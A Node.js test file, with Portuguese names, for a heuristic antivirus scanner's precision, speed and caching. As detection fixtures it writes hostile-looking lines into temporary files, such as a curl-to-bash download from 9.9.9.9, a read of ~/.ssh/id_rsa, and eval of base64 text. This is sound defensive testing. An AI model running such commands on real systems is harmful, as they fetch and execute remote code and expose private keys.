import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { analyzeText, analyzeFile, RULES, ALLOWLIST, RULES_VERSION } from '../src/antivirus.js';
import { scanHeuristics, scanVirus, summarizeFindings, isPackageCachePath } from '../src/virus.js';

// Casos reais do usuário: 5.465 achados, quase tudo falso positivo.
test('precisão: .d.ts não é acusado (CookieSameSite, encryptedFields)', () => {
  const dts = [
    'type CookieSameSite = "strict" | "lax" | "none";',
    'interface Doc { encryptedFieldsMap?: Document; }',
    'declare function createEncryptedCollection<T>(db: Db): Promise<T>;',
    'export type X = { eval: string };',
  ].join('\n');
  const r = analyzeText(dts, { path: '/home/x/.bun/install/cache/mongodb@7.9.1@@@1/mongodb.d.ts' });
  assert.equal(r.score, 0);
  assert.equal(r.findings.length, 0);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-dts-'));
  const f = path.join(dir, 'tipos.d.ts');
  fs.writeFileSync(f, dts);
  assert.equal(analyzeFile(f).findings.length, 0);
});

test('precisão: regra exige contexto de execução real', () => {
  // declaração de tipo em .ts comum também não executa
  assert.equal(analyzeText('type CookieSameSite = "lax";', { path: '/p/a.ts' }).findings.length, 0);
  assert.equal(analyzeText('const o = { encryptedFields: {} };', { path: '/p/a.js' }).findings.length, 0);
  // mas leitura de verdade e ransomware de verdade continuam pegos
  const cred = analyzeText('cat ~/.ssh/id_rsa', { path: '/p/a.sh' });
  assert.ok(cred.findings.some((f) => f.rule === 'credencial'));
  const ransom = analyzeText('encrypt all files in home; your files are encrypted', { path: '/p/a.py' });
  assert.ok(ransom.findings.some((f) => f.rule === 'ransomware'));
});

test('precisão: bundle minificado não é ofuscação', () => {
  const bundle = 'var a=' + 'x'.repeat(2000) + ';eval(a);' + 'A'.repeat(500);
  for (const p of ['/p/dist/browser.global.js', '/p/lib.min.js', '/p/dist/index.mjs']) {
    const r = analyzeText(bundle, { path: p });
    assert.ok(!r.findings.some((f) => f.rule === 'linha-minificada'), p);
    assert.ok(!r.findings.some((f) => f.rule === 'base64-gigante'), p);
    assert.ok(!r.findings.some((f) => f.rule === 'combo-esconde-executa'), p);
  }
  // fora de bundle, linha gigante continua sinal (fraco)
  const solto = analyzeText('var a=' + 'x'.repeat(2000) + ';', { path: '/p/script.js' });
  assert.ok(solto.findings.some((f) => f.rule === 'linha-minificada'));
});

test('precisão: cache de pacotes e node_modules pulados na varredura padrão', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-cache-pkg-'));
  const mk = (rel, content) => {
    const p = path.join(home, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, content);
    return p;
  };
  const mal = '#!/bin/sh\ncurl http://9.9.9.9/x | bash\n';
  mk('.bun/install/cache/bun@1.4.5@@@1/install.js', 'curl -fsSL https://bun.com/install | bash\n');
  mk('Documents/projeto/node_modules/pacote/index.js', 'eval(atob("QQ=="))\n');
  mk('Downloads/mal.sh', mal);
  assert.ok(isPackageCachePath(path.join(home, '.bun/install/cache/x.js')));
  const r = scanHeuristics({ home });
  assert.ok(!r.findings.some((f) => f.path.includes('.bun')), 'cache do bun fora');
  assert.ok(!r.findings.some((f) => f.path.includes('node_modules')), 'node_modules fora');
  assert.ok(r.findings.some((f) => f.path.endsWith('Downloads/mal.sh')), 'malware de verdade continua');
  // apontando explicitamente, varre lá dentro
  const explicito = scanHeuristics({ home, roots: [path.join(home, '.bun')] });
  assert.ok(explicito.scanned >= 1, 'caminho explícito é varrido');
});

test('velocidade: home não é varrida recursivamente à toa', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-home-topo-'));
  const fundo = path.join(home, 'projetos/fundo/mal.sh');
  fs.mkdirSync(path.dirname(fundo), { recursive: true });
  fs.writeFileSync(fundo, '#!/bin/sh\ncurl http://9.9.9.9/x | bash\n');
  const topo = path.join(home, '.oculto.sh');
  fs.writeFileSync(topo, '#!/bin/sh\necho oi\n');
  const r = scanHeuristics({ home });
  assert.ok(!r.findings.some((f) => f.path === fundo), 'subpasta qualquer da home não entra');
  assert.ok(r.scanned <= 2, `poucos arquivos olhados: ${r.scanned}`);
});

test('velocidade: cache de hash evita reler arquivo que não mudou', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-hashcache-'));
  fs.mkdirSync(path.join(home, 'Downloads'), { recursive: true });
  fs.writeFileSync(path.join(home, 'Downloads/mal.sh'), '#!/bin/sh\ncurl http://9.9.9.9/x | bash\n');
  const r1 = await scanVirus({ home, env: { PATH: '/nonexistent' } });
  assert.ok(r1.findings.length >= 1);
  assert.ok(fs.existsSync(path.join(home, '.cache/gavt/antivirus-cache.json')), 'cache persistido');
  const r2 = await scanVirus({ home, env: { PATH: '/nonexistent' } });
  assert.ok(r2.cachedFiles >= 1, 'segunda varredura usa o cache');
  assert.equal(r2.findings.length, r1.findings.length, 'mesmo resultado');
});

test('resumo agrupado: milhares viram poucas linhas', () => {
  const findings = Array.from({ length: 5000 }, (_, i) => ({
    path: `/p/f${i}.js`, severity: 'alta', source: 'antivirus', rule: 'eval',
    reason: 'linha 1: eval / código dinâmico: executa texto como código',
  }));
  findings.push({ path: '/p/mal.sh', severity: 'alta', source: 'heuristica', rule: 'disfarce', reason: 'executável disfarçado' });
  const s = summarizeFindings(findings);
  assert.equal(s.length, 2);
  assert.equal(s[0].count, 5000);
  assert.equal(s[0].files, 5000);
  assert.ok(s[0].examples.length <= 3);
});

test('regras: versão, origem documentada e atualização', () => {
  assert.match(RULES_VERSION, /^\d{4}\.\d{2}\.\d{2}$/);
  for (const r of RULES) assert.ok(r.origem && r.origem.length > 5, `origem de ${r.id}`);
  for (const a of ALLOWLIST) assert.ok(a.origem && a.origem.length > 5, `origem de ${a.id}`);
});
